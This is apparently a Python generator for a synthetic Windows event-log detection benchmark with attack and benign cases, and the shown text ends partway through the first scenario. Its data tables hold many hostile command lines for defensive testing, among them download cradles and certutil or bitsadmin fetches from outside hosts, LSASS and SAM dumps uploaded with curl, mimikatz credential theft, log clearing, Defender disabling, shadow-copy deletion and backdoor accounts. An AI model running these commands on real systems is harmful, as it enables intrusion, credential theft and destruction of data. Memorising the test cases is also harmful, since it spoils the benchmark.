"""
Bộ sinh Dữ liệu Đánh giá Chuẩn mực Quy mô Lớn: 600 Ca Kiểm thử Toàn diện
- Bài 1 (Atomic & Signatures): Đúng 200 ca (50 Attack + 150 Normal)
- Bài 2 (Multi-stage & LotL Correlation): Đúng 200 ca (50 Attack + 150 Normal)
- Bài 3 (Accidental Mistakes & Hard Negatives): Đúng 200 ca (50 Attack + 150 Normal)
Tổng cộng: 600 ca độc lập (150 Attack / 25.0% + 450 Benign / 75.0%)
"""
import csv
import json
import os
import shutil
from xml.sax.saxutils import escape as _xml_escape
import sys
from datetime import datetime, timedelta
from pathlib import Path

# UTF-8 cho Windows console
if sys.stdout and hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8")
if sys.stderr and hasattr(sys.stderr, "reconfigure"):
    sys.stderr.reconfigure(encoding="utf-8")

BASE = Path(__file__).resolve().parent.parent  # thư mục gốc winlog-agent (file này ở core/)
BENCH_DIR = BASE / "data_benchmark"

XML_HEADER = "<Events>"
XML_FOOTER = "</Events>"


# ---------------------------------------------------------------------------------------------
# 35 chuỗi tấn công (Bài 2, ca 16-50) và 35 ca né tránh phòng thủ (Bài 3, ca 16-50).
# Mỗi ca là một kịch bản KHÁC NHAU với dấu hiệu tấn công rõ ràng (tải payload từ URL ngoài, base64,
# tắt Defender, xoá log, tạo tài khoản admin...). Thay cho mẫu lặp "Invoke-Stage -Step k" cũ vốn chỉ
# có đúng một cờ `-ep bypass` mà prompt hiện tại cố ý coi là bình thường.
# Dữ liệu là log TỔNG HỢP, các lệnh chỉ nằm trong file XML, không bao giờ được thực thi.
# ---------------------------------------------------------------------------------------------
def _p(cmd: str, user: str = "attacker") -> tuple:
    return (4688, {"SubjectUserName": user, "CommandLine": cmd})


def _enc(script: str) -> str:
    import base64
    return base64.b64encode(script.encode("utf-16le")).decode("ascii")


_C2 = "http://update-check.xyz/a.ps1"
_STAGER = f"IEX (New-Object Net.WebClient).DownloadString('{_C2}')"

B2_CHAINS_16_50 = [
    ("dl_cradle_then_run_key", "MultiStage", "Chuỗi: PowerShell tải stager từ URL ngoài -> ghi khóa Registry Run để duy trì.", "T1059.001 / T1547.001",
     [_p(f"powershell.exe -nop -w hidden -c \"{_STAGER}\""),
      _p("reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d \"C:\\Users\\Public\\upd.exe\" /f")], [_STAGER]),
    ("certutil_download_then_schtask", "MultiStage", "Chuỗi: certutil tải file thực thi từ URL ngoài -> tạo scheduled task chạy với quyền SYSTEM.", "T1105 / T1053.005",
     [_p("certutil.exe -urlcache -split -f http://198.51.100.23/svc.exe C:\\Users\\Public\\svc.exe"),
      _p("schtasks.exe /create /tn \"WinSvcHelper\" /tr C:\\Users\\Public\\svc.exe /sc onstart /ru SYSTEM")], []),
    ("bitsadmin_download_then_exec", "MultiStage", "Chuỗi: bitsadmin tải payload từ máy chủ lạ -> chạy payload từ thư mục Public.", "T1197 / T1204",
     [_p("bitsadmin.exe /transfer job1 /download /priority high http://203.0.113.50/p.exe C:\\Users\\Public\\p.exe"),
      _p("C:\\Users\\Public\\p.exe")], []),
    ("encoded_ps_then_clear_security", "MultiStage", "Chuỗi: PowerShell -EncodedCommand tải mã độc -> xoá nhật ký Security để che dấu vết.", "T1059.001 / T1070.001",
     [_p(f"powershell.exe -nop -w hidden -enc {_enc(_STAGER)}"), (1102, {}), _p("wevtutil.exe cl Security")], []),
    ("defender_off_then_download", "MultiStage", "Chuỗi: tắt Defender Realtime Monitoring -> tải công cụ tấn công từ URL ngoài.", "T1562.001 / T1105",
     [_p("powershell.exe -c \"Set-MpPreference -DisableRealtimeMonitoring $true\""),
      _p("certutil.exe -urlcache -f http://198.51.100.77/tool.exe C:\\Windows\\Temp\\tool.exe")],
     ["Set-MpPreference -DisableRealtimeMonitoring $true"]),
    ("create_admin_backdoor_user", "MultiStage", "Chuỗi: tạo tài khoản mới -> thêm vào nhóm Administrators làm backdoor.", "T1136.001 / T1098",
     [_p("net.exe user svc_backup P@ssw0rd2026! /add"), _p("net.exe localgroup Administrators svc_backup /add")], []),
    ("vss_delete_then_disable_recovery", "Impact", "Chuỗi ransomware: xoá shadow copy -> tắt chế độ khôi phục khởi động.", "T1490",
     [_p("vssadmin.exe delete shadows /all /quiet"), _p("bcdedit.exe /set {default} recoveryenabled no")], []),
    ("procdump_lsass_then_upload", "MultiStage", "Chuỗi: procdump dump LSASS -> tải tệp dump lên máy chủ ngoài bằng curl.", "T1003.001 / T1041",
     [_p("procdump.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\ls.dmp"),
      _p("curl.exe -T C:\\Windows\\Temp\\ls.dmp http://203.0.113.9/upload")], []),
    ("comsvcs_minidump_then_compress", "MultiStage", "Chuỗi: comsvcs.dll MiniDump lsass -> nén tệp dump để tuồn ra ngoài.", "T1003.001 / T1560",
     [_p("rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Windows\\Temp\\l.dmp full"),
      _p("tar.exe -czf C:\\Windows\\Temp\\l.tgz -C C:\\Windows\\Temp l.dmp")], []),
    ("reg_save_hives_then_exfil", "MultiStage", "Chuỗi: lưu hive SAM/SYSTEM ra tệp -> gửi ra máy chủ ngoài.", "T1003.002 / T1048",
     [_p("reg.exe save HKLM\\SAM C:\\Windows\\Temp\\s.save /y"), _p("reg.exe save HKLM\\SYSTEM C:\\Windows\\Temp\\y.save /y"),
      _p("curl.exe -T C:\\Windows\\Temp\\s.save ftp://203.0.113.9/")], []),
    ("mimikatz_pth_then_psexec", "LateralMovement", "Chuỗi: mimikatz Pass-the-Hash -> PsExec chạy lệnh trên máy chủ khác.", "T1550.002 / T1569.002",
     [_p("mimikatz.exe \"privilege::debug\" \"sekurlsa::pth /user:admin /domain:corp /ntlm:aad3b435b51404eeaad3b435b51404ee\""),
      _p("psexec.exe \\\\192.168.1.40 -s cmd.exe /c whoami")], []),
    ("bruteforce_rdp_then_add_user", "MultiStage", "Chuỗi: dò mật khẩu 5 lần -> RDP thành công từ IP lạ -> tạo tài khoản mới.", "T1110 / T1078 / T1136",
     [(4625, {"TargetUserName": "admin", "IpAddress": "194.26.29.15", "LogonType": "10"})] * 5 +
     [(4624, {"TargetUserName": "admin", "IpAddress": "194.26.29.15", "LogonType": "10"}),
      _p("net.exe user helpdesk2 Passw0rd!9 /add", "admin")], []),
    ("firewall_off_then_enable_rdp", "MultiStage", "Chuỗi: tắt Windows Firewall mọi profile -> bật Remote Desktop qua Registry.", "T1562.004 / T1021.001",
     [_p("netsh.exe advfirewall set allprofiles state off"),
      _p("reg.exe add \"HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\" /v fDenyTSConnections /t REG_DWORD /d 0 /f")], []),
    ("malicious_service_install", "Persistence", "Chuỗi: tạo service chạy cmd /c payload từ thư mục Temp.", "T1543.003",
     [_p("sc.exe create WinHelperSvc binPath= \"cmd.exe /c C:\\Windows\\Temp\\bd.exe\" start= auto"),
      (7045, {"ServiceName": "WinHelperSvc", "ImagePath": "cmd.exe /c C:\\Windows\\Temp\\bd.exe"})], []),
    ("remote_schtask_encoded_ps", "LateralMovement", "Chuỗi: tạo scheduled task từ xa chạy PowerShell mã hóa trên máy chủ khác.", "T1053.005",
     [_p(f"schtasks.exe /create /s 192.168.1.60 /tn Sync /tr \"powershell.exe -nop -enc {_enc(_STAGER)}\" /sc once /st 00:00 /ru SYSTEM")], []),
    ("wmic_shadow_delete_then_clear_log", "Impact", "Chuỗi: xoá shadow copy bằng wmic -> xoá nhật ký System.", "T1490 / T1070.001",
     [_p("wmic.exe shadowcopy delete /nointeractive"), _p("wevtutil.exe cl System")], []),
    ("ntdsutil_ifm_then_archive", "CredentialAccess", "Chuỗi: ntdsutil tạo bản sao IFM của NTDS.dit -> nén lại để mang ra ngoài.", "T1003.003 / T1560",
     [_p("ntdsutil.exe \"ac i ntds\" \"ifm\" \"create full C:\\Windows\\Temp\\ntds\" q q"),
      _p("tar.exe -czf C:\\Windows\\Temp\\ntds.tgz -C C:\\Windows\\Temp ntds")], []),
    ("rubeus_kerberoast_then_net_use", "CredentialAccess", "Chuỗi: Rubeus Kerberoast -> truy cập admin share bằng tài khoản vừa lấy.", "T1558.003 / T1021.002",
     [_p("Rubeus.exe kerberoast /outfile:C:\\Windows\\Temp\\h.txt"),
      _p("net.exe use \\\\192.168.1.30\\C$ /user:CORP\\svc_sql Summer2026!")], []),
    ("golden_ticket_mimikatz", "CredentialAccess", "Chuỗi: mimikatz lấy hash krbtgt -> tạo Golden Ticket.", "T1558.001",
     [_p("mimikatz.exe \"lsadump::dcsync /user:krbtgt\" exit"),
      _p("mimikatz.exe \"kerberos::golden /user:fake /domain:corp.local /sid:S-1-5-21-1 /krbtgt:00 /ptt\" exit")], []),
    ("rdp_group_then_user", "Persistence", "Chuỗi: tạo tài khoản -> thêm vào nhóm Remote Desktop Users và Administrators.", "T1136 / T1098",
     [_p("net.exe user rdpuser Rdp@2026! /add"), _p("net.exe localgroup \"Remote Desktop Users\" rdpuser /add"),
      _p("net.exe localgroup Administrators rdpuser /add")], []),
    ("iwr_outfile_then_start", "MultiStage", "Chuỗi: Invoke-WebRequest tải exe từ URL ngoài -> Start-Process chạy payload.", "T1105 / T1204",
     [_p("powershell.exe -c \"Invoke-WebRequest -Uri http://198.51.100.88/pay.exe -OutFile C:\\Users\\Public\\pay.exe\""),
      _p("powershell.exe -c \"Start-Process C:\\Users\\Public\\pay.exe\"")],
     ["Invoke-WebRequest -Uri http://198.51.100.88/pay.exe -OutFile C:\\Users\\Public\\pay.exe"]),
    ("mshta_remote_hta_then_schtask", "MultiStage", "Chuỗi: mshta chạy file HTA từ URL ngoài -> tạo scheduled task duy trì.", "T1218.005 / T1053.005",
     [_p("mshta.exe http://malware-drop.net/a.hta"),
      _p("schtasks.exe /create /tn Cleaner /tr \"mshta.exe http://malware-drop.net/a.hta\" /sc hourly")], []),
    ("regsvr32_sct_then_clear_log", "MultiStage", "Chuỗi: regsvr32 nạp scriptlet từ URL ngoài -> xoá nhật ký Security.", "T1218.010 / T1070.001",
     [_p("regsvr32.exe /s /n /u /i:http://malware-drop.net/b.sct scrobj.dll"), _p("wevtutil.exe cl Security")], []),
    ("clear_three_logs", "DefenseEvasion", "Chuỗi: xoá lần lượt nhật ký Security, System và Application.", "T1070.001",
     [_p("wevtutil.exe cl Security"), _p("wevtutil.exe cl System"), _p("wevtutil.exe cl Application")], []),
    ("stop_defender_service", "DefenseEvasion", "Chuỗi: dừng dịch vụ WinDefend -> vô hiệu hoá khởi động của dịch vụ.", "T1562.001",
     [_p("sc.exe stop WinDefend"), _p("sc.exe config WinDefend start= disabled")], []),
    ("encoded_ps_then_defender_exclusion", "DefenseEvasion", "Chuỗi: PowerShell mã hóa tải mã độc -> thêm thư mục Public vào danh sách loại trừ Defender.", "T1059.001 / T1562.001",
     [_p(f"powershell.exe -nop -enc {_enc(_STAGER)}"),
      _p("powershell.exe -c \"Add-MpPreference -ExclusionPath C:\\Users\\Public\"")],
     ["Add-MpPreference -ExclusionPath C:\\Users\\Public"]),
    ("defender_exclusion_then_copy_payload", "DefenseEvasion", "Chuỗi: loại trừ thư mục khỏi Defender -> tải payload vào chính thư mục đó.", "T1562.001 / T1105",
     [_p("powershell.exe -c \"Add-MpPreference -ExclusionPath C:\\ProgramData\\Intel\""),
      _p("bitsadmin.exe /transfer j2 http://203.0.113.70/rat.exe C:\\ProgramData\\Intel\\rat.exe")],
     ["Add-MpPreference -ExclusionPath C:\\ProgramData\\Intel"]),
    ("wmic_remote_encoded_ps", "LateralMovement", "Chuỗi: wmic gọi tạo tiến trình PowerShell mã hóa trên máy chủ khác.", "T1047",
     [_p(f"wmic.exe /node:192.168.1.90 /user:admin /password:Adm1n! process call create \"powershell.exe -nop -enc {_enc(_STAGER)}\"")], []),
    ("cmdkey_vaultcmd_dump", "CredentialAccess", "Chuỗi: liệt kê thông tin đăng nhập đã lưu bằng cmdkey và vaultcmd -> dùng để kết nối admin share.", "T1555.004",
     [_p("cmdkey.exe /list"), _p("vaultcmd.exe /listcreds:\"Windows Credentials\" /all"),
      _p("net.exe use \\\\192.168.1.20\\ADMIN$ /user:CORP\\backup_admin Bk@2026")], []),
    ("add_domain_admin", "PrivilegeEscalation", "Chuỗi: thêm tài khoản vào nhóm Domain Admins -> kiểm tra lại thành viên nhóm.", "T1098",
     [_p("net.exe group \"Domain Admins\" attacker2 /add /domain"), _p("net.exe group \"Domain Admins\" /domain")], []),
    ("plink_reverse_then_schtask", "CommandAndControl", "Chuỗi: plink tạo reverse tunnel ra máy chủ ngoài -> scheduled task giữ kết nối.", "T1572 / T1053.005",
     [_p("plink.exe -R 8443:127.0.0.1:445 tunnel@203.0.113.40 -pw Tun@2026 -N"),
      _p("schtasks.exe /create /tn NetKeep /tr \"plink.exe -R 8443:127.0.0.1:445 tunnel@203.0.113.40 -pw Tun@2026 -N\" /sc onstart")], []),
    ("rclone_exfil_cloud", "Exfiltration", "Chuỗi: rclone đồng bộ thư mục tài liệu lên dịch vụ lưu trữ ngoài.", "T1567.002",
     [_p("rclone.exe config create mega mega user attacker@mail.com pass abc123"),
      _p("rclone.exe copy C:\\Users\\victim\\Documents mega:loot --transfers 8")], []),
    ("utilman_replace_backdoor", "Persistence", "Chuỗi: takeown utilman.exe -> ghi đè bằng cmd.exe làm backdoor màn hình đăng nhập.", "T1546.008",
     [_p("takeown.exe /f C:\\Windows\\System32\\utilman.exe"),
      _p("cmd.exe /c copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\utilman.exe")], []),
    ("registry_password_hunt_then_net_use", "CredentialAccess", "Chuỗi: quét Registry tìm mật khẩu -> dùng kết quả truy cập chia sẻ mạng.", "T1552.002",
     [_p("reg.exe query HKLM /f password /t REG_SZ /s"), _p("reg.exe query HKCU /f password /t REG_SZ /s"),
      _p("net.exe use \\\\192.168.1.25\\C$ /user:CORP\\sqlsvc Passw0rd123")], []),
    ("certutil_decode_run_clear_log", "MultiStage", "Chuỗi: certutil giải mã payload base64 -> chạy payload -> xoá nhật ký Security.", "T1140 / T1204 / T1070.001",
     [_p("certutil.exe -decode C:\\Users\\Public\\a.b64 C:\\Users\\Public\\a.exe"), _p("C:\\Users\\Public\\a.exe"),
      _p("wevtutil.exe cl Security")], []),
]

B3_EVASION_16_50 = [
    ("defender_disable_realtime", "DefenseEvasion", "Tắt Windows Defender Realtime Monitoring bằng Set-MpPreference.", "T1562.001",
     [_p("powershell.exe -c \"Set-MpPreference -DisableRealtimeMonitoring $true\"", "stealth_actor")], ["Set-MpPreference -DisableRealtimeMonitoring $true"]),
    ("defender_exclusion_path", "DefenseEvasion", "Thêm thư mục Public vào danh sách loại trừ của Defender.", "T1562.001",
     [_p("powershell.exe -c \"Add-MpPreference -ExclusionPath C:\\Users\\Public\"", "stealth_actor")], ["Add-MpPreference -ExclusionPath C:\\Users\\Public"]),
    ("defender_policy_registry", "DefenseEvasion", "Tắt Defender qua chính sách Registry DisableAntiSpyware.", "T1562.001",
     [_p("reg.exe add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v DisableAntiSpyware /t REG_DWORD /d 1 /f", "stealth_actor")], []),
    ("clear_powershell_operational_log", "DefenseEvasion", "Xoá nhật ký Microsoft-Windows-PowerShell/Operational để che dấu lệnh đã chạy.", "T1070.001",
     [_p("wevtutil.exe cl \"Microsoft-Windows-PowerShell/Operational\"", "stealth_actor")], []),
    ("clear_eventlog_cmdlet", "DefenseEvasion", "Xoá nhật ký Security bằng cmdlet Clear-EventLog.", "T1070.001",
     [_p("powershell.exe -c \"Clear-EventLog -LogName Security\"", "stealth_actor")], ["Clear-EventLog -LogName Security"]),
    ("auditpol_clear", "DefenseEvasion", "Xoá toàn bộ chính sách audit bằng auditpol /clear.", "T1562.002",
     [_p("auditpol.exe /clear /y", "stealth_actor")], []),
    ("wevtutil_disable_security_log", "DefenseEvasion", "Tắt kênh nhật ký Security bằng wevtutil sl /e:false.", "T1562.002",
     [_p("wevtutil.exe sl Security /e:false", "stealth_actor")], []),
    ("firewall_disable_all", "DefenseEvasion", "Tắt Windows Firewall cho mọi profile.", "T1562.004",
     [_p("netsh.exe advfirewall set allprofiles state off", "stealth_actor")], []),
    ("unload_sysmon_driver", "DefenseEvasion", "Gỡ driver Sysmon khỏi bộ lọc để mù giám sát.", "T1562.001",
     [_p("fltmc.exe unload SysmonDrv", "stealth_actor")], []),
    ("stop_defender_service_disable", "DefenseEvasion", "Dừng và vô hiệu hoá dịch vụ Windows Defender bằng PowerShell.", "T1562.001",
     [_p("powershell.exe -c \"Stop-Service WinDefend -Force; Set-Service WinDefend -StartupType Disabled\"", "stealth_actor")],
     ["Stop-Service WinDefend -Force; Set-Service WinDefend -StartupType Disabled"]),
    ("certutil_decode_payload", "DefenseEvasion", "certutil giải mã tệp base64 thành tệp thực thi trong thư mục Public.", "T1140",
     [_p("certutil.exe -decode C:\\Users\\Public\\p.b64 C:\\Users\\Public\\p.exe", "stealth_actor")], []),
    ("certutil_urlcache_download", "Execution", "certutil tải tệp thực thi từ URL ngoài.", "T1105",
     [_p("certutil.exe -urlcache -split -f http://198.51.100.200/inst.exe C:\\Windows\\Temp\\inst.exe", "stealth_actor")], []),
    ("bitsadmin_transfer_download", "Execution", "bitsadmin tải payload từ máy chủ ngoài.", "T1197",
     [_p("bitsadmin.exe /transfer d3 /download /priority normal http://203.0.113.15/m.exe C:\\Windows\\Temp\\m.exe", "stealth_actor")], []),
    ("encoded_command_iex", "Execution", "PowerShell -EncodedCommand giấu lệnh IEX tải mã từ URL ngoài.", "T1059.001",
     [_p(f"powershell.exe -nop -w hidden -enc {_enc(_STAGER)}", "stealth_actor")], []),
    ("hidden_iex_downloadstring", "Execution", "PowerShell ẩn cửa sổ chạy IEX DownloadString từ URL ngoài.", "T1059.001",
     [_p(f"powershell.exe -nop -w hidden -c \"{_STAGER}\"", "stealth_actor")], [_STAGER]),
    ("curl_download_exe", "Execution", "curl.exe tải tệp thực thi từ URL ngoài vào thư mục Temp.", "T1105",
     [_p("curl.exe -o C:\\Windows\\Temp\\x.exe http://198.51.100.31/x.exe", "stealth_actor")], []),
    ("mshta_remote_hta", "DefenseEvasion", "mshta chạy tệp HTA từ URL ngoài.", "T1218.005",
     [_p("mshta.exe http://malware-drop.net/run.hta", "stealth_actor")], []),
    ("msiexec_remote_package", "DefenseEvasion", "msiexec cài gói MSI từ URL ngoài ở chế độ im lặng.", "T1218.007",
     [_p("msiexec.exe /q /i http://203.0.113.60/pkg.msi", "stealth_actor")], []),
    ("odbcconf_regsvr_dll", "DefenseEvasion", "odbcconf nạp DLL độc hại qua tham số REGSVR.", "T1218.008",
     [_p("odbcconf.exe /a {REGSVR C:\\Users\\Public\\evil.dll}", "stealth_actor")], []),
    ("installutil_payload_dll", "DefenseEvasion", "InstallUtil chạy DLL độc hại từ thư mục Public.", "T1218.004",
     [_p("C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U C:\\Users\\Public\\payload.dll", "stealth_actor")], []),
    ("msbuild_inline_task", "DefenseEvasion", "MSBuild biên dịch và chạy tệp project độc hại từ thư mục Public.", "T1127.001",
     [_p("C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe C:\\Users\\Public\\payload.xml", "stealth_actor")], []),
    ("forfiles_encoded_ps", "DefenseEvasion", "forfiles gián tiếp chạy PowerShell mã hóa.", "T1202",
     [_p(f"forfiles.exe /p C:\\Windows\\System32 /m notepad.exe /c \"cmd.exe /c powershell.exe -nop -enc {_enc(_STAGER)}\"", "stealth_actor")], []),
    ("pcalua_proxy_exec", "DefenseEvasion", "pcalua.exe chạy tệp thực thi từ thư mục Public để né giám sát.", "T1202",
     [_p("pcalua.exe -a C:\\Users\\Public\\evil.exe", "stealth_actor")], []),
    ("wmic_xsl_remote", "DefenseEvasion", "wmic nạp tệp XSL từ URL ngoài để chạy mã.", "T1220",
     [_p("wmic.exe os get /format:\"http://203.0.113.80/x.xsl\"", "stealth_actor")], []),
    ("vssadmin_delete_shadows", "Impact", "Xoá toàn bộ shadow copy bằng vssadmin.", "T1490",
     [_p("vssadmin.exe delete shadows /all /quiet", "stealth_actor")], []),
    ("wbadmin_delete_catalog", "Impact", "Xoá catalog sao lưu bằng wbadmin.", "T1490",
     [_p("wbadmin.exe delete catalog -quiet", "stealth_actor")], []),
    ("bcdedit_ignore_failures", "Impact", "Tắt chế độ khôi phục khởi động bằng bcdedit.", "T1490",
     [_p("bcdedit.exe /set {default} recoveryenabled no", "stealth_actor")], []),
    ("schtasks_encoded_system", "Persistence", "Tạo scheduled task chạy PowerShell mã hóa mỗi 5 phút với quyền SYSTEM.", "T1053.005",
     [_p(f"schtasks.exe /create /tn Updater /tr \"powershell.exe -nop -enc {_enc(_STAGER)}\" /sc minute /mo 5 /ru SYSTEM", "stealth_actor")], []),
    ("run_key_hidden_powershell", "Persistence", "Ghi khóa Registry Run chạy PowerShell ẩn khi đăng nhập.", "T1547.001",
     [_p("reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Sync /t REG_SZ /d \"powershell.exe -w hidden -nop -f C:\\Users\\Public\\s.ps1\" /f", "stealth_actor")], []),
    ("winlogon_userinit_hijack", "Persistence", "Sửa giá trị Userinit của Winlogon để chạy thêm payload.", "T1547.004",
     [_p("reg.exe add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\" /v Userinit /t REG_SZ /d \"C:\\Windows\\system32\\userinit.exe,C:\\Users\\Public\\bd.exe\" /f", "stealth_actor")], []),
    ("create_admin_account", "Persistence", "Tạo tài khoản mới và thêm vào nhóm Administrators.", "T1136.001",
     [_p("net.exe user maint P@ssw0rd2026! /add", "stealth_actor"), _p("net.exe localgroup Administrators maint /add", "stealth_actor")], []),
    ("esentutl_copy_ntds", "CredentialAccess", "esentutl sao chép NTDS.dit qua Volume Shadow Copy.", "T1003.003",
     [_p("esentutl.exe /y /vss C:\\Windows\\NTDS\\ntds.dit /d C:\\Windows\\Temp\\ntds.dit", "stealth_actor")], []),
    ("alternate_data_stream_hide", "DefenseEvasion", "Giấu tệp thực thi trong Alternate Data Stream của một tệp văn bản.", "T1564.004",
     [_p("cmd.exe /c type C:\\Users\\Public\\payload.exe > C:\\Users\\Public\\readme.txt:evil.exe", "stealth_actor")], []),
    ("timestomp_payload", "DefenseEvasion", "Sửa thời gian ghi của payload để lẫn vào tệp hệ thống.", "T1070.006",
     [_p("powershell.exe -c \"(Get-Item C:\\Users\\Public\\p.exe).LastWriteTime = '01/01/2019 08:00:00'\"", "stealth_actor")],
     ["(Get-Item C:\\Users\\Public\\p.exe).LastWriteTime = '01/01/2019 08:00:00'"]),
    ("sc_create_service_temp_payload", "Persistence", "Tạo service tự khởi động chạy payload từ thư mục Temp.", "T1543.003",
     [_p("sc.exe create WinUpdSvc binPath= \"C:\\Windows\\Temp\\upd.exe\" start= auto", "stealth_actor")], []),
]
assert len(B2_CHAINS_16_50) == 35 and len(B3_EVASION_16_50) == 35


def format_win_time(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.0000000Z")


def create_security_event_xml(
    event_id: int,
    time_str: str,
    record_id: int,
    data_dict: dict,
    computer: str = "WORKSTATION-SOC.corp.local",
) -> str:
    defaults = {
        "SubjectUserSid": "S-1-5-21-3686947128-2095841011-3536572084-1001",
        "SubjectUserName": "-",
        "SubjectDomainName": "CORP",
        "SubjectLogonId": "0x3e7",
        "TargetUserSid": "S-1-5-21-3686947128-2095841011-3536572084-1002",
        "TargetUserName": "-",
        "TargetDomainName": "CORP",
        "TargetLogonId": "0x0",
        "LogonType": "2",
        "IpAddress": "-",
        "WorkstationName": "WORKSTATION-SOC",
        "Status": "0x0",
        "SubStatus": "0x0",
        "ProcessId": "0x4",
        "NewProcessId": "0x1200",
        "NewProcessName": "",
        "CommandLine": "",
        "ParentProcessName": "C:\\Windows\\System32\\explorer.exe",
    }
    merged = {**defaults, **data_dict}
    # escape &, <, > (vd 2>&1 trong lệnh PowerShell) để XML luôn hợp lệ; trình đọc sẽ giải mã lại đúng nguyên văn
    data_items = "".join([f"<Data Name='{k}'>{_xml_escape(str(merged[k]))}</Data>" for k in merged if merged[k] != ""])
    return (
        f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        f"<System>"
        f"<Provider Name='Microsoft-Windows-Security-Auditing' Guid='{{54849625-5478-4994-A5BA-3E3B0328C30D}}'/>"
        f"<EventID>{event_id}</EventID>"
        f"<Version>2</Version>"
        f"<Level>0</Level>"
        f"<Task>12544</Task>"
        f"<Opcode>0</Opcode>"
        f"<Keywords>0x8020000000000000</Keywords>"
        f"<TimeCreated SystemTime='{time_str}'/>"
        f"<EventRecordID>{record_id}</EventRecordID>"
        f"<Correlation/>"
        f"<Execution ProcessID='4' ThreadID='204'/>"
        f"<Channel>Security</Channel>"
        f"<Computer>{computer}</Computer>"
        f"<Security/>"
        f"</System>"
        f"<EventData>{data_items}</EventData>"
        f"</Event>"
    )


def create_powershell_event_xml(
    script_text: str,
    time_str: str,
    record_id: int,
    computer: str = "WORKSTATION-SOC.corp.local",
) -> str:
    escaped_text = (
        script_text.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace("'", "&apos;")
        .replace('"', "&quot;")
    )
    return (
        f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>"
        f"<System>"
        f"<Provider Name='Microsoft-Windows-PowerShell' Guid='{{A0C1853B-5C40-4B15-8766-3CF1C58F985A}}'/>"
        f"<EventID>4104</EventID>"
        f"<Version>1</Version>"
        f"<Level>3</Level>"
        f"<Task>2</Task>"
        f"<Opcode>15</Opcode>"
        f"<Keywords>0x0</Keywords>"
        f"<TimeCreated SystemTime='{time_str}'/>"
        f"<EventRecordID>{record_id}</EventRecordID>"
        f"<Correlation/>"
        f"<Execution ProcessID='4388' ThreadID='6892'/>"
        f"<Channel>Microsoft-Windows-PowerShell/Operational</Channel>"
        f"<Computer>{computer}</Computer>"
        f"<Security/>"
        f"</System>"
        f"<EventData>"
        f"<Data Name='MessageNumber'>1</Data>"
        f"<Data Name='MessageTotal'>1</Data>"
        f"<Data Name='ScriptBlockText'>{escaped_text}</Data>"
        f"<Data Name='ScriptBlockId'>5b271d50-1361-460b-a197-0123456789ab</Data>"
        f"</EventData>"
        f"</Event>"
    )


def write_case(target_dir: Path, case_id: str, category: str, ground_truth: str, desc: str, mitre: str, scenario_name: str, sec_events: list, ps_events: list):
    case_folder = target_dir / case_id
    case_folder.mkdir(parents=True, exist_ok=True)

    sec_xml = XML_HEADER + "\n" + "\n".join(sec_events) + "\n" + XML_FOOTER
    ps_xml = XML_HEADER + "\n" + "\n".join(ps_events) + "\n" + XML_FOOTER

    (case_folder / "security.xml").write_text(sec_xml, encoding="utf-8")
    (case_folder / "powershell.xml").write_text(ps_xml, encoding="utf-8")

    manifest = {
        "case_id": case_id,
        "category": category,
        "ground_truth": ground_truth,
        "description": desc,
        "mitre_technique": mitre,
        "scenario": scenario_name,
        "generated_at": datetime.now().isoformat(),
    }
    (case_folder / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")
    return manifest


# ==============================================================================
# BÀI 1: TỪNG SỰ KIỆN ĐƠN LẺ & CHỮ KÝ TĨNH (Atomic & Signatures) - 200 CA
# ==============================================================================
def build_scenario_1():
    target = BENCH_DIR / "bai_1_chu_ky_tinh"
    target.mkdir(parents=True, exist_ok=True)
    base_time = datetime(2026, 10, 26, 8, 0, 0)
    manifests = []

    attack_defs = [
        ("case_b1_att_01_mimikatz_sekurlsa", "CredentialAccess", "Mimikatz: Trích xuất mật khẩu rõ từ LSASS qua sekurlsa::logonpasswords.", "T1003.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -c \"Invoke-Mimikatz -Command 'privilege::debug sekurlsa::logonpasswords'\""}],
         ["Invoke-Mimikatz -Command 'privilege::debug sekurlsa::logonpasswords'"]),
        ("case_b1_att_02_procdump_lsass", "CredentialAccess", "Procdump: Dump bộ nhớ LSASS ra file dmp để trích xuất offline.", "T1003.001",
         [{"SubjectUserName": "attacker", "CommandLine": "procdump.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\lsass.dmp"}], []),
        ("case_b1_att_03_powershell_encoded_c2", "Execution", "PowerShell Encoded Command: Thực thi lệnh nén Base64 ẩn danh.", "T1059.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwAyAC4AeAB5AHoALwBiAC4AcABzADEAJwApAA=="}],
         ["IEX (New-Object Net.WebClient).DownloadString('http://c2.xyz/b.ps1')"]),
        ("case_b1_att_04_disable_windefend", "DefenseEvasion", "Vô hiệu hóa tính năng giám sát thời gian thực của Windows Defender.", "T1562.001",
         [{"SubjectUserName": "attacker", "CommandLine": "powershell.exe -Command Set-MpPreference -DisableRealtimeMonitoring $true"}],
         ["Set-MpPreference -DisableRealtimeMonitoring $true"]),
        ("case_b1_att_05_clear_security_log", "DefenseEvasion", "Xóa sạch toàn bộ nhật ký sự kiện Security qua wevtutil.", "T1070.001",
         [{"SubjectUserName": "attacker", "CommandLine": "wevtutil.exe cl Security"}], []),
